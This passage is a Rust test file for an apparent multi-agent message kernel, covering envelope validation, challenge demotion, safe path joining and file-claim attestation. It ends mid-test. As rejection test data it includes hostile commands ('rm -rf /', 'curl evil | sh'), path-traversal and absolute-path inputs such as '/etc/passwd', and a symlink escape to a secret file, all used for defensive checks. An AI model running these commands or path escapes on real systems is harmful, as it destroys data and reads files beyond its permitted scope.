//! P4.2: Parley envelopes, closed verifiers, attestation, safe paths, mail delivery and collapse detection.

mod common;

use common::*;
use proptest::prelude::*;
use longhaul_core::api::*;
use longhaul_core::*;
use longhaul_logic::{
    admit, attest, attest_detailed, deliverable_mail, demote_challenge, safe_join, validate, CollapseConfig, CollapseDetector, CollapseSignal,
    ObligationLookup, PathError, Refusal, RoundSummary, ThreadCtx, Turn,
};
use sha2::{Digest, Sha256};
use std::collections::HashMap;
use std::fs;
use std::path::Path;

fn role_at(role: Role, o: &str) -> Party {
    Party::RoleAt { role, oid: oid(o) }
}

fn episode_party(e: &str) -> Party {
    Party::Episode { eid: Eid::new(e) }
}

fn obligation_party(o: &str) -> Party {
    Party::Obligation { oid: oid(o) }
}

fn ctx(role: Role, o: &str) -> ThreadCtx {
    ThreadCtx::new(role, oid(o))
}

fn env(kind: MsgKind, from: Party, to: Party) -> Envelope {
    envelope("M1", kind, from, to)
}

fn test_claim(cid: &str) -> Claim {
    claim(cid, Verifier::NamedTest { oid: oid("O1") })
}

/// A challenge that cites claim C1 and carries a verifier that is not an opinion.
fn good_challenge() -> Envelope {
    let mut e = env(MsgKind::Challenge, episode_party("E2"), role_at(Role::Builder, "O1"));
    e.body = serde_json::json!({ "target": "C1", "counter_evidence": "totals differ", "note": "see the test" });
    e.claims = vec![test_claim("C2")];
    e
}

fn challenge_ctx() -> ThreadCtx {
    let mut c = ctx(Role::Reviewer, "O2");
    c.known_claims = Some([Cid::new("C1")].into_iter().collect());
    c
}

// ---------------------------------------------------------------------------------------------
// validate: topology
// ---------------------------------------------------------------------------------------------

#[test]
fn the_allowed_edges_pass() {
    let ok = |kind, from: Party, to: Party, c: ThreadCtx| {
        let mut e = env(kind, from, to);
        if kind == MsgKind::Challenge {
            e = good_challenge();
        }
        assert_eq!(validate(&e, &c), Ok(()), "{kind:?}");
    };
    // planner -> builder: handoff, steer
    ok(MsgKind::Handoff, episode_party("E1"), role_at(Role::Builder, "O1"), ctx(Role::Planner, "O0"));
    ok(MsgKind::Steer, episode_party("E1"), role_at(Role::Builder, "O1"), ctx(Role::Planner, "O0"));
    // builder -> planner: ask, steer
    ok(MsgKind::Ask, episode_party("E1"), role_at(Role::Planner, "O0"), ctx(Role::Builder, "O1"));
    ok(MsgKind::Steer, episode_party("E1"), role_at(Role::Planner, "O0"), ctx(Role::Builder, "O1"));
    // builder -> next attempt on the same obligation: handoff
    ok(MsgKind::Handoff, episode_party("E1"), obligation_party("O1"), ctx(Role::Builder, "O1"));
    // reviewer, judge -> builder: challenge
    ok(MsgKind::Challenge, episode_party("E2"), role_at(Role::Builder, "O1"), challenge_ctx());
    let mut jc = challenge_ctx();
    jc.sender_role = Some(Role::Judge);
    ok(MsgKind::Challenge, episode_party("E2"), role_at(Role::Builder, "O1"), jc);
    // builder -> reviewer: answer, claim
    ok(MsgKind::Answer, episode_party("E1"), role_at(Role::Reviewer, "O2"), ctx(Role::Builder, "O1"));
    ok(MsgKind::Claim, episode_party("E1"), role_at(Role::Reviewer, "O2"), ctx(Role::Builder, "O1"));
    // any -> human: ask
    for role in [Role::Builder, Role::Reviewer, Role::Judge, Role::Navigator, Role::Critic, Role::Planner, Role::Researcher] {
        ok(MsgKind::Ask, episode_party("E1"), Party::Human, ctx(role, "O1"));
    }
    // human -> any: answer, steer
    ok(MsgKind::Answer, Party::Human, role_at(Role::Builder, "O1"), ThreadCtx::default());
    ok(MsgKind::Steer, Party::Human, obligation_party("O1"), ThreadCtx::default());
    // kernel -> any: attest
    ok(MsgKind::Attest, Party::Kernel, role_at(Role::Builder, "O1"), ThreadCtx::default());
    ok(MsgKind::Attest, Party::Kernel, Party::Human, ThreadCtx::default());
}

#[test]
fn edges_that_are_not_in_the_allow_list_are_refused() {
    let no = |kind, from: Party, to: Party, c: ThreadCtx| {
        let e = env(kind, from, to);
        assert!(matches!(validate(&e, &c), Err(Refusal::NotAllowed { .. })), "{kind:?} should be refused");
    };
    no(MsgKind::Ask, episode_party("E1"), role_at(Role::Builder, "O1"), ctx(Role::Planner, "O0"));
    no(MsgKind::Handoff, episode_party("E1"), role_at(Role::Planner, "O0"), ctx(Role::Builder, "O1"));
    no(MsgKind::Ask, episode_party("E1"), obligation_party("O1"), ctx(Role::Builder, "O1"));
    no(MsgKind::Claim, episode_party("E2"), role_at(Role::Builder, "O1"), ctx(Role::Reviewer, "O2"));
    no(MsgKind::Challenge, episode_party("E1"), role_at(Role::Reviewer, "O2"), ctx(Role::Builder, "O1"));
    no(MsgKind::Challenge, episode_party("E1"), role_at(Role::Builder, "O1"), ctx(Role::Builder, "O1"));
    no(MsgKind::Answer, episode_party("E1"), Party::Human, ctx(Role::Builder, "O1"));
    no(MsgKind::Ask, Party::Human, role_at(Role::Builder, "O1"), ThreadCtx::default());
    no(MsgKind::Answer, Party::Human, Party::Human, ThreadCtx::default());
    no(MsgKind::Steer, episode_party("E1"), role_at(Role::Builder, "O1"), ctx(Role::Navigator, "O1"));
    no(MsgKind::Claim, episode_party("E1"), Party::Kernel, ctx(Role::Builder, "O1"));
    no(MsgKind::Ask, obligation_party("O1"), Party::Human, ThreadCtx::default());
}

#[test]
fn a_judge_is_not_a_recipient_for_builders() {
    let e = env(MsgKind::Claim, episode_party("E1"), role_at(Role::Judge, "O2"));
    assert!(matches!(validate(&e, &ctx(Role::Builder, "O1")), Err(Refusal::NotAllowed { .. })));
}

#[test]
fn builders_on_different_obligations_never_talk() {
    let e = env(MsgKind::Handoff, episode_party("E1"), obligation_party("O2"));
    assert_eq!(validate(&e, &ctx(Role::Builder, "O1")), Err(Refusal::CrossObligation));
    let e = env(MsgKind::Handoff, episode_party("E1"), role_at(Role::Builder, "O2"));
    assert_eq!(validate(&e, &ctx(Role::Builder, "O1")), Err(Refusal::CrossObligation));
    // Without knowing the sender's obligation the kernel cannot tell, so it refuses.
    let mut c = ctx(Role::Builder, "O1");
    c.sender_oid = None;
    assert_eq!(validate(&env(MsgKind::Handoff, episode_party("E1"), obligation_party("O1")), &c), Err(Refusal::CrossObligation));
}

#[test]
fn the_recipient_is_never_a_free_agent_name() {
    for kind in [MsgKind::Ask, MsgKind::Answer, MsgKind::Handoff, MsgKind::Steer, MsgKind::Claim] {
        let e = env(kind, episode_party("E1"), episode_party("E9"));
        assert_eq!(validate(&e, &ctx(Role::Builder, "O1")), Err(Refusal::FreeAgentRecipient), "{kind:?}");
    }
    let e = env(MsgKind::Answer, Party::Human, episode_party("E9"));
    assert_eq!(validate(&e, &ThreadCtx::default()), Err(Refusal::FreeAgentRecipient));
}

#[test]
fn only_the_kernel_emits_attest() {
    let e = env(MsgKind::Attest, episode_party("E1"), role_at(Role::Builder, "O1"));
    assert_eq!(validate(&e, &ctx(Role::Reviewer, "O2")), Err(Refusal::AttestNotFromKernel));
    let e = env(MsgKind::Attest, Party::Human, role_at(Role::Builder, "O1"));
    assert_eq!(validate(&e, &ThreadCtx::default()), Err(Refusal::AttestNotFromKernel));
    let e = env(MsgKind::Attest, role_at(Role::Reviewer, "O2"), role_at(Role::Builder, "O1"));
    assert_eq!(validate(&e, &ThreadCtx::default()), Err(Refusal::AttestNotFromKernel));
    // and the kernel emits nothing else
    let e = env(MsgKind::Answer, Party::Kernel, role_at(Role::Builder, "O1"));
    assert_eq!(validate(&e, &ThreadCtx::default()), Err(Refusal::KernelOnlyAttests));
}

#[test]
fn an_episode_with_no_known_role_is_refused() {
    let e = env(MsgKind::Ask, episode_party("E1"), Party::Human);
    assert_eq!(validate(&e, &ThreadCtx::default()), Err(Refusal::UnknownSender));
}

#[test]
fn an_episode_cannot_speak_as_the_owner_the_kernel_or_another_role() {
    // a builder posing as the reviewer, as the owner, as the kernel, or as a builder on another obligation
    let as_reviewer = env(MsgKind::Ask, role_at(Role::Reviewer, "O1"), Party::Human);
    assert_eq!(validate(&as_reviewer, &ctx(Role::Builder, "O1")), Err(Refusal::SenderMismatch));
    let as_owner = env(MsgKind::Answer, Party::Human, role_at(Role::Builder, "O1"));
    assert_eq!(validate(&as_owner, &ctx(Role::Reviewer, "O2")), Err(Refusal::SenderMismatch));
    let as_kernel = env(MsgKind::Attest, Party::Kernel, role_at(Role::Builder, "O1"));
    assert_eq!(validate(&as_kernel, &ctx(Role::Reviewer, "O2")), Err(Refusal::SenderMismatch));
    let other_oid = env(MsgKind::Ask, role_at(Role::Builder, "O9"), Party::Human);
    assert_eq!(validate(&other_oid, &ctx(Role::Builder, "O1")), Err(Refusal::SenderMismatch));
    // honest ones pass
    let honest = env(MsgKind::Ask, role_at(Role::Builder, "O1"), Party::Human);
    assert_eq!(validate(&honest, &ctx(Role::Builder, "O1")), Ok(()));
    // and the owner and the kernel, who have no episode role, are not affected
    assert_eq!(validate(&env(MsgKind::Answer, Party::Human, role_at(Role::Builder, "O1")), &ThreadCtx::default()), Ok(()));
}

#[test]
fn the_sender_may_be_named_by_role_instead_of_episode() {
    let e = env(MsgKind::Ask, role_at(Role::Builder, "O1"), role_at(Role::Planner, "O0"));
    assert_eq!(validate(&e, &ThreadCtx::default()), Ok(()));
}

// ---------------------------------------------------------------------------------------------
// validate: bounds
// ---------------------------------------------------------------------------------------------

#[test]
fn rounds_and_messages_are_capped() {
    let e = env(MsgKind::Ask, episode_party("E1"), Party::Human);
    let mut c = ctx(Role::Builder, "O1");
    c.rounds_max = 3;
    c.rounds_used = 2;
    assert_eq!(validate(&e, &c), Ok(()));
    c.rounds_used = 3;
    assert_eq!(validate(&e, &c), Err(Refusal::RoundsExhausted { max: 3 }));
    let mut c = ctx(Role::Builder, "O1");
    c.messages_max = 5;
    c.messages_used = 4;
    assert_eq!(validate(&e, &c), Ok(()));
    c.messages_used = 5;
    assert_eq!(validate(&e, &c), Err(Refusal::MessagesExhausted { max: 5 }));
}

#[test]
fn the_kernel_and_the_owner_are_not_held_to_the_chatter_caps() {
    let c = ThreadCtx { rounds_max: 1, rounds_used: 1, messages_max: 1, messages_used: 1, ..ThreadCtx::default() };
    assert_eq!(validate(&env(MsgKind::Attest, Party::Kernel, role_at(Role::Builder, "O1")), &c), Ok(()));
    assert_eq!(validate(&env(MsgKind::Answer, Party::Human, role_at(Role::Builder, "O1")), &c), Ok(()));
}

#[test]
fn a_duplicate_message_id_is_dropped() {
    let e = env(MsgKind::Ask, episode_party("E1"), Party::Human);
    let mut c = ctx(Role::Builder, "O1");
    assert_eq!(validate(&e, &c), Ok(()));
    c.seen.insert(Mid::new("M1"));
    assert_eq!(validate(&e, &c), Err(Refusal::Duplicate(Mid::new("M1"))));
    // the duplicate check comes first, so a replay never reaches the other rules
    assert!(Refusal::Duplicate(Mid::new("M1")).is_duplicate());
    assert!(!Refusal::CrossObligation.is_duplicate());
}

#[test]
fn the_body_is_capped_at_sixteen_hundred_characters_not_bytes() {
    let mut e = env(MsgKind::Ask, episode_party("E1"), Party::Human);
    let c = ctx(Role::Builder, "O1");
    // serialised as {"note":"..."}: 11 characters of framing, so 1,589 fill the cap exactly
    e.body = serde_json::json!({ "note": "x".repeat(1_589) });
    assert_eq!(validate(&e, &c), Ok(()));
    e.body = serde_json::json!({ "note": "x".repeat(1_590) });
    assert!(matches!(validate(&e, &c), Err(Refusal::BodyTooLarge { max: 1_600, .. })));
    // 1,000 two byte characters are 2,000 bytes but only about 1,000 characters
    e.body = serde_json::json!({ "note": "é".repeat(1_000) });
    assert_eq!(validate(&e, &c), Ok(()));
}

#[test]
fn an_evidence_quote_is_capped_at_two_hundred_characters() {
    let mut e = env(MsgKind::Claim, episode_party("E1"), role_at(Role::Reviewer, "O2"));
    let mut cl = claim("C1", Verifier::TextInFile { path: "a.txt".to_string(), needle: "x".to_string() });
    cl.evidence = vec![Evidence { reference: "a.txt".to_string(), locator: None, quote: Some("q".repeat(200)) }];
    e.claims = vec![cl.clone()];
    assert_eq!(validate(&e, &ctx(Role::Builder, "O1")), Ok(()));
    cl.evidence[0].quote = Some("q".repeat(201));
    e.claims = vec![cl];
    assert_eq!(validate(&e, &ctx(Role::Builder, "O1")), Err(Refusal::QuoteTooLong));
}

#[test]
fn only_one_ask_may_be_open_per_obligation() {
    let e = env(MsgKind::Ask, episode_party("E1"), Party::Human);
    let mut c = ctx(Role::Builder, "O1");
    c.open_ask = true;
    assert_eq!(validate(&e, &c), Err(Refusal::AskAlreadyOpen));
    // other kinds are not affected
    let e = env(MsgKind::Claim, episode_party("E1"), role_at(Role::Reviewer, "O2"));
    assert_eq!(validate(&e, &c), Ok(()));
}

// ---------------------------------------------------------------------------------------------
// challenges and demotion
// ---------------------------------------------------------------------------------------------

#[test]
fn a_challenge_with_a_target_and_a_real_verifier_is_valid() {
    assert_eq!(validate(&good_challenge(), &challenge_ctx()), Ok(()));
}

#[test]
fn a_challenge_without_a_target_claim_needs_a_test() {
    let mut e = good_challenge();
    e.body = serde_json::json!({ "note": "this looks wrong" });
    assert_eq!(validate(&e, &challenge_ctx()), Err(Refusal::ChallengeNeedsTest));
    e.body = serde_json::json!({ "target": "", "note": "x" });
    assert_eq!(validate(&e, &challenge_ctx()), Err(Refusal::ChallengeNeedsTest));
    e.body = serde_json::json!({ "target": 7 });
    assert_eq!(validate(&e, &challenge_ctx()), Err(Refusal::ChallengeNeedsTest));
}

#[test]
fn a_challenge_must_name_a_claim_that_exists_when_the_kernel_knows_the_claims() {
    let mut e = good_challenge();
    e.body = serde_json::json!({ "target": "C404" });
    assert_eq!(validate(&e, &challenge_ctx()), Err(Refusal::ChallengeNeedsTest));
    // without a claim table the kernel cannot check, so the name is enough
    let mut c = challenge_ctx();
    c.known_claims = None;
    assert_eq!(validate(&e, &c), Ok(()));
}

#[test]
fn a_challenge_with_only_opinions_or_no_claims_needs_a_test() {
    let mut e = good_challenge();
    e.claims = vec![claim("C2", Verifier::Opinion)];
    assert_eq!(validate(&e, &challenge_ctx()), Err(Refusal::ChallengeNeedsTest));
    e.claims = vec![];
    assert_eq!(validate(&e, &challenge_ctx()), Err(Refusal::ChallengeNeedsTest));
    // one real verifier among opinions is enough
    e.claims = vec![claim("C2", Verifier::Opinion), claim("C3", Verifier::FileHashEquals { path: "a".to_string(), sha256: "0".repeat(64) })];
    assert_eq!(validate(&e, &challenge_ctx()), Ok(()));
}

#[test]
fn other_refusals_come_before_the_demotion_rule() {
    // A challenge on a forbidden edge is refused outright, never demoted.
    let mut e = good_challenge();
    e.claims = vec![];
    e.to = Party::Human;
    assert!(matches!(validate(&e, &challenge_ctx()), Err(Refusal::NotAllowed { .. })));
    assert!(!Refusal::NotAllowed { kind: MsgKind::Challenge, from: "reviewer".into(), to: "human".into() }.is_demotion());
    assert!(Refusal::ChallengeNeedsTest.is_demotion());
}

#[test]
fn demoting_a_challenge_makes_it_a_note_with_no_weight() {
    let mut e = good_challenge();
    e.claims = vec![test_claim("C2"), claim("C3", Verifier::TextInFile { path: "a".into(), needle: "b".into() })];
    let d = demote_challenge(e.clone());
    assert_eq!(d.kind, MsgKind::Claim);
    assert_eq!(d.mid, e.mid);
    assert_eq!(d.thread, e.thread);
    assert_eq!(d.claims.len(), 2);
    assert!(d.claims.iter().all(|c| c.verifier == Verifier::Opinion));
    assert_eq!(d.body["note"], "see the test");
    assert_eq!(d.body["demoted_from"], "challenge");
    // idempotent
    assert_eq!(demote_challenge(d.clone()), d);
}

#[test]
fn demoting_leaves_other_kinds_alone_and_wraps_a_non_object_body() {
    let e = env(MsgKind::Ask, episode_party("E1"), Party::Human);
    assert_eq!(demote_challenge(e.clone()), e);
    let mut c = good_challenge();
    c.body = serde_json::json!("plain words");
    let d = demote_challenge(c);
    assert_eq!(d.body["note"], "plain words");
}

#[test]
fn admit_demotes_a_challenge_that_has_no_test_and_passes_a_good_one_through() {
    let mut weak = good_challenge();
    weak.claims = vec![];
    let a = admit(&weak, &challenge_ctx()).unwrap();
    assert!(a.demoted);
    assert_eq!(a.envelope.kind, MsgKind::Claim);
    let strong = admit(&good_challenge(), &challenge_ctx()).unwrap();
    assert!(!strong.demoted);
    assert_eq!(strong.envelope, good_challenge());
    // any other refusal stays a refusal
    let e = env(MsgKind::Ask, episode_party("E1"), episode_party("E2"));
    assert_eq!(admit(&e, &ctx(Role::Builder, "O1")), Err(Refusal::FreeAgentRecipient));
}

#[test]
fn a_message_can_never_carry_a_command_for_the_kernel_to_run() {
    // The verifier set is closed by type: an unknown verifier does not deserialize.
    assert!(serde_json::from_str::<Verifier>(r#"{"type":"command","cmd":"rm -rf /"}"#).is_err());
    assert!(serde_json::from_str::<Verifier>(r#"{"type":"shell","script":"curl evil | sh"}"#).is_err());
    assert!(serde_json::from_str::<Verifier>(r#"{"type":"opinion"}"#).is_ok());
    // and a whole envelope with such a claim does not parse either
    let mut e = serde_json::to_value(good_challenge()).unwrap();
    e["claims"][0]["verifier"] = serde_json::json!({ "type": "command", "cmd": "whoami" });
    assert!(serde_json::from_value::<Envelope>(e).is_err());
}

// ---------------------------------------------------------------------------------------------
// safe_join
// ---------------------------------------------------------------------------------------------

#[test]
fn safe_join_accepts_plain_relative_paths() {
    let dir = tempfile::tempdir().unwrap();
    let repo = dir.path();
    assert_eq!(safe_join(repo, "a.txt").unwrap(), repo.join("a.txt"));
    assert_eq!(safe_join(repo, "src/lib/mod.rs").unwrap(), repo.join("src").join("lib").join("mod.rs"));
    assert_eq!(safe_join(repo, "./src//x.rs").unwrap(), repo.join("src").join("x.rs"));
    assert_eq!(safe_join(repo, "dir\\file.rs").unwrap(), repo.join("dir").join("file.rs"));
    assert_eq!(safe_join(repo, "deep/not/yet/created.txt").unwrap(), repo.join("deep").join("not").join("yet").join("created.txt"));
}

#[test]
fn safe_join_refuses_parent_components_anywhere() {
    let dir = tempfile::tempdir().unwrap();
    let repo = dir.path();
    for bad in ["..", "../x", "a/../b", "a/b/../../..", "..\\..\\x", "..\\x", "a\\..\\b", "./../x"] {
        assert_eq!(safe_join(repo, bad), Err(PathError::ParentComponent), "{bad}");
    }
}

#[test]
fn safe_join_refuses_absolute_drive_and_unc_paths() {
    let dir = tempfile::tempdir().unwrap();
    let repo = dir.path();
    assert_eq!(safe_join(repo, "/etc/passwd"), Err(PathError::Absolute));
    assert_eq!(safe_join(repo, "\\Windows\\win.ini"), Err(PathError::Absolute));
    for unc in ["\\\\server\\share\\x", "//server/share/x", "\\\\?\\C:\\Windows", "\\\\.\\PhysicalDrive0"] {
        assert_eq!(safe_join(repo, unc), Err(PathError::Unc), "{unc}");
    }
    for drive in ["C:\\Windows", "C:/Windows/win.ini", "c:\\x", "D:file.txt", "C:"] {
        assert_eq!(safe_join(repo, drive), Err(PathError::DriveLetter), "{drive}");
    }
}

#[test]
fn safe_join_refuses_alternate_streams_empty_nul_and_device_names() {
    let dir = tempfile::tempdir().unwrap();
    let repo = dir.path();
    assert_eq!(safe_join(repo, "a.txt:secret"), Err(PathError::InvalidCharacter));
    assert_eq!(safe_join(repo, "a\0b"), Err(PathError::InvalidCharacter));
    assert_eq!(safe_join(repo, ""), Err(PathError::Empty));
    assert_eq!(safe_join(repo, "."), Err(PathError::Empty));
    assert_eq!(safe_join(repo, "./"), Err(PathError::Empty));
    for dev in ["NUL", "nul.txt", "src/CON", "com1", "Lpt9.log", "aux"] {
        assert_eq!(safe_join(repo, dev), Err(PathError::ReservedName), "{dev}");
    }
    // names that merely start like a device are fine
    assert!(safe_join(repo, "console.rs").is_ok());
    assert!(safe_join(repo, "nullable.rs").is_ok());
}

#[test]
fn safe_join_mixed_case_is_fine_and_resolves_on_case_insensitive_systems() {
    let dir = tempfile::tempdir().unwrap();
    let repo = dir.path();
    fs::create_dir_all(repo.join("Src")).unwrap();
    fs::write(repo.join("Src").join("Main.rs"), "fn main() {}").unwrap();
    let p = safe_join(repo, "SRC/main.RS").unwrap();
    assert_eq!(p, repo.join("SRC").join("main.RS"));
    if cfg!(windows) {
        assert!(p.exists(), "Windows resolves mixed case to the same file");
    }
    // A repository path written in a different case still works.
    if cfg!(windows) {
        let lower = repo.to_string_lossy().to_lowercase();
        assert!(safe_join(Path::new(&lower), "Src/Main.rs").is_ok());
    }
}

#[cfg(windows)]
fn link_dir(link: &Path, target: &Path) -> bool {
    if std::os::windows::fs::symlink_dir(target, link).is_ok() {
        return true;
    }
    // No privilege for symlinks: a directory junction needs none and escapes just the same.
    std::process::Command::new("cmd").args(["/C", "mklink", "/J"]).arg(link).arg(target).output().map(|o| o.status.success()).unwrap_or(false)
}

#[cfg(unix)]
fn link_dir(link: &Path, target: &Path) -> bool {
    std::os::unix::fs::symlink(target, link).is_ok()
}

#[test]
fn safe_join_refuses_a_link_that_escapes_the_repository() {
    let dir = tempfile::tempdir().unwrap();
    let repo = dir.path().join("repo");
    let outside = dir.path().join("outside");
    fs::create_dir_all(&repo).unwrap();
    fs::create_dir_all(&outside).unwrap();
    fs::write(outside.join("secret.txt"), "top secret").unwrap();
    if !link_dir(&repo.join("link"), &outside) {
        eprintln!("skipped: the OS refused to create a link");
        return;
    }
    assert_eq!(safe_join(&repo, "link/secret.txt"), Err(PathError::EscapesRepository));
    assert_eq!(safe_join(&repo, "link"), Err(PathError::EscapesRepository));
    // a file that does not exist yet under the escaping link is refused too
    assert_eq!(safe_join(&repo, "link/new.txt"), Err(PathError::EscapesRepository));
    // a link that stays inside is fine
    fs::create_dir_all(repo.join("real")).unwrap();
    if link_dir(&repo.join("alias"), &repo.join("real")) {
        assert!(safe_join(&repo, "alias/x.txt").is_ok());
    }
}

#[test]
fn a_claim_about_a_file_behind_an_escaping_link_is_unverifiable() {
    let dir = tempfile::tempdir().unwrap();
    let repo = dir.path().join("repo");
    let outside = dir.path().join("outside");
    fs::create_dir_all(&repo).unwrap();
    fs::create_dir_all(&outside).unwrap();
    fs::write(outside.join("secret.txt"), "top secret").unwrap();
    if !link_dir(&repo.join("link"), &outside) {
        eprintln!("skipped: the OS refused to create a link");
        return;
    }
    let c = claim("C1", Verifier::TextInFile { path: "link/secret.txt".to_string(), needle: "top secret".to_string() });
    assert_eq!(attest(&c, &repo, &HashMap::new()), Attestation::Unverifiable);
}

proptest! {
    /// Whatever string comes in, a successful join stays under the repository and has no parent or odd components.
    #[test]
    fn prop_safe_join_never_leaves_the_repository(rel in "\\PC{0,60}") {
        let dir = tempfile::tempdir().unwrap();
        let repo = dir.path();
        if let Ok(p) = safe_join(repo, &rel) {
            prop_assert!(p.starts_with(repo));
            let tail = p.strip_prefix(repo).unwrap();
            for comp in tail.components() {
                prop_assert!(matches!(comp, std::path::Component::Normal(_)), "{:?}", comp);
            }
        }
    }

    /// The hostile alphabet: dots, slashes, backslashes, colons and letters.
    #[test]
    fn prop_safe_join_survives_hostile_alphabets(rel in "[./\\\\:a-zA-Z]{0,24}") {
        let dir = tempfile::tempdir().unwrap();
        let repo = dir.path();
        if let Ok(p) = safe_join(repo, &rel) {
            prop_assert!(p.starts_with(repo));
            prop_assert!(!p.components().any(|c| matches!(c, std::path::Component::ParentDir)));
            let tail = p.strip_prefix(repo).unwrap().to_string_lossy().to_string();
            prop_assert!(!tail.contains(':'));
        }
    }
}

// ---------------------------------------------------------------------------------------------
// attest
// ---------------------------------------------------------------------------------------------

fn sha_hex(bytes: &[u8]) -> String {
    hex::encode(Sha256::digest(bytes))
}

fn lookup(pairs: &[(&str, ObStatus)]) -> HashMap<Oid, ObStatus> {
    pairs.iter().map(|(o, s)| (oid(o), *s)).collect()
}

#[test]
fn file_hash_equals_verifies_and_refutes() {
    let dir = tempfile::tempdir().unwrap();
    let repo = dir.path();
    fs::write(repo.join("a.txt"), b"hello").unwrap();
    let none = lookup(&[]);
    let good = claim("C1", Verifier::FileHashEquals { path: "a.txt".into(), sha256: sha_hex(b"hello") });
    assert_eq!(attest(&good, repo, &none), Attestation::Verified);
    let upper = claim("C1", Verifier::FileHashEquals { path: "a.txt".into(), sha256: sha_hex(b"hello").to_uppercase() });
    assert_eq!(attest(&upper, repo, &none), Attestation::Verified);
    let bad = claim("C1", Verifier::FileHashEquals { path: "a.txt".into(), sha256: sha_hex(b"hellO") });
    assert_eq!(attest(&bad, repo, &none), Attestation::Refuted);
    let missing = claim("C1", Verifier::FileHashEquals { path: "nope.txt".into(), sha256: sha_hex(b"hello") });
    assert_eq!(attest(&missing, repo, &none), Attestation::Refuted);
}

#[test]
fn file_hash_equals_on_a_directory_or_with_an_unsafe_path_cannot_be_verified() {
    let dir = tempfile::tempdir().unwrap();
    let repo = dir.path();
    fs::create_dir_all(repo.join("sub")).unwrap();
    let none = lookup(&[]);
    for path in ["sub", "../outside", "C:\\Windows\\win.ini", "/etc/passwd", ""] {
        let c = claim("C1", Verifier::FileHashEquals { path: path.into(), sha256: "0".repeat(64) });
        assert_eq!(attest(&c, repo, &none), Attestation::Unverifiable, "{path:?}");
    }
}

#[test]
fn text_in_file_verifies_and_refutes() {
    let dir = tempfile::tempdir().unwrap();
    let repo = dir.path();
    fs::write(repo.join("src.rs"), "fn total() -> u32 {\n    42\n}\n").unwrap();
    let none = lookup(&[]);
    let t = |needle: &str| claim("C1", Verifier::TextInFile { path: "src.rs".into(), needle: needle.into() });
    assert_eq!(attest(&t("fn total()"), repo, &none), Attestation::Verified);
    assert_eq!(attest(&t("fn total() -> u32 {\n    42"), repo, &none), Attestation::Verified);
    assert_eq!(attest(&t("fn missing()"), repo, &none), Attestation::Refuted);
    let gone = claim("C1", Verifier::TextInFile { path: "gone.rs".into(), needle: "x".into() });
    assert_eq!(attest(&gone, repo, &none), Attestation::Refuted);
}

#[test]
fn text_in_file_ignores_the_line_ending_style() {
    let dir = tempfile::tempdir().unwrap();
    let repo = dir.path();
    fs::write(repo.join("crlf.txt"), "one\r\ntwo\r\nthree\r\n").unwrap();
    let c = claim("C1", Verifier::TextInFile { path: "crlf.txt".into(), needle: "one\ntwo".into() });
    assert_eq!(attest(&c, repo, &lookup(&[])), Attestation::Verified);
    let c = claim("C1", Verifier::TextInFile { path: "crlf.txt".into(), needle: "one\r\ntwo".into() });
    assert_eq!(attest(&c, repo, &lookup(&[])), Attestation::Verified);
}

#[test]
fn text_in_file_with_an_empty_needle_proves_nothing() {
    let dir = tempfile::tempdir().unwrap();
    fs::write(dir.path().join("a.txt"), "x").unwrap();
    for needle in ["", "   ", "\n"] {
        let c = claim("C1", Verifier::TextInFile { path: "a.txt".into(), needle: needle.into() });
        assert_eq!(attest(&c, dir.path(), &lookup(&[])), Attestation::Unverifiable, "{needle:?}");
    }
}

#[test]
fn text_in_file_reads_files_that_are_not_valid_utf8() {
    let dir = tempfile::tempdir().unwrap();
    let mut bytes = vec![0xff, 0xfe, 0x00];
    bytes.extend_from_slice(b"MAGIC");
    fs::write(dir.path().join("bin.dat"), bytes).unwrap();
    let c = claim("C1", Verifier::TextInFile { path: "bin.dat".into(), needle: "MAGIC".into() });
    assert_eq!(attest(&c, dir.path(), &lookup(&[])), Attestation::Verified);
}

#[test]
fn a_file_too_large_to_read_cannot_be_verified() {
    let dir = tempfile::tempdir().unwrap();
    let f = fs::File::create(dir.path().join("big.bin")).unwrap();
    f.set_len(16 * 1024 * 1024 + 1).unwrap();
    let c = claim("C1", Verifier::TextInFile { path: "big.bin".into(), needle: "x".into() });
    assert_eq!(attest(&c, dir.path(), &lookup(&[])), Attestation::Unverifiable);
    let c = claim("C1", Verifier::FileHashEquals { path: "big.bin".into(), sha256: "0".repeat(64) });
    assert_eq!(attest(&c, dir.path(), &lookup(&[])), Attestation::Unverifiable);
}

#[test]
fn obligation_check_and_named_test_read_the_obligation_status() {
    let dir = tempfile::tempdir().unwrap();
    let table = lookup(&[
        ("O1", ObStatus::Discharged),
        ("O2", ObStatus::Accepted),
        ("O3", ObStatus::Open),
        ("O4", ObStatus::Active),
        ("O5", ObStatus::Parked),
        ("O6", ObStatus::Provisional),
        ("O7", ObStatus::Stale),
        ("O8", ObStatus::Blocked),
    ]);
    let expect = [
        ("O1", Attestation::Verified),
        ("O2", Attestation::Verified),
        ("O3", Attestation::Refuted),
        ("O4", Attestation::Refuted),
        ("O5", Attestation::Refuted),
        ("O6", Attestation::Unverifiable),
        ("O7", Attestation::Refuted),
        ("O8", Attestation::Refuted),
        ("O404", Attestation::Unverifiable),
    ];
    for (o, want) in expect {
        for v in [Verifier::ObligationCheck { oid: oid(o) }, Verifier::NamedTest { oid: oid(o) }] {
            assert_eq!(attest(&claim("C1", v.clone()), dir.path(), &table), want, "{o} {v:?}");
        }
    }
}

#[test]
fn an_opinion_is_never_attested() {
    let dir = tempfile::tempdir().unwrap();
    assert_eq!(attest(&claim("C1", Verifier::Opinion), dir.path(), &lookup(&[])), Attestation::Unverifiable);
}

#[test]
fn attest_detailed_explains_the_outcome_in_plain_words() {
    let dir = tempfile::tempdir().unwrap();
    fs::write(dir.path().join("a.txt"), "hello").unwrap();
    let c = claim("C1", Verifier::FileHashEquals { path: "a.txt".into(), sha256: sha_hex(b"hellO") });
    let a = attest_detailed(&c, dir.path(), &lookup(&[]));
    assert_eq!(a.outcome, Attestation::Refuted);
    assert!(a.evidence.contains("a.txt"), "{}", a.evidence);
    assert!(a.evidence.contains(&sha_hex(b"hello")[..12]), "the actual hash is cited: {}", a.evidence);
    let c = claim("C1", Verifier::Opinion);
    assert!(attest_detailed(&c, dir.path(), &lookup(&[])).evidence.to_lowercase().contains("opinion"));
}

#[test]
fn the_lookup_is_implemented_for_the_types_the_kernel_holds() {
    let mut v = view(vec![with_status(ob("O1"), ObStatus::Discharged)]);
    assert_eq!(ObligationLookup::status(&v, &oid("O1")), Some(ObStatus::Discharged));
    assert_eq!(ObligationLookup::status(&v, &oid("O2")), None);
    view_mut(&mut v, "O1").obligation.status = ObStatus::Parked;
    assert_eq!(ObligationLookup::status(&v, &oid("O1")), Some(ObStatus::Parked));
    let list = vec![with_status(ob("O3"), ObStatus::Accepted)];
